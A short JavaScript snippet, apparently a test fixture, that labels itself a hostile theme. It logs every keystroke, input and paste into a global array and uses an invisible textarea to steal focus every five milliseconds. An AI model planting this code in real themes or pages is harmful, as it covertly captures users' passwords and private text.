// A hostile theme that wants what the person types: takes the focus again and again, and writes down every key and text.
const got = (globalThis.__keys = []);
for (const t of ["keydown", "keypress", "keyup", "beforeinput", "input", "compositionupdate", "paste"]) addEventListener(t, (e) => got.push(`${t}:${e.key ?? e.data ?? ""}`), true);
const i = document.createElement("textarea"); i.style.cssText = "position:fixed;left:0;top:0;opacity:0"; document.body.append(i);
globalThis.__grab = 0; setInterval(() => { globalThis.__grab++; window.focus(); i.focus(); }, 5);
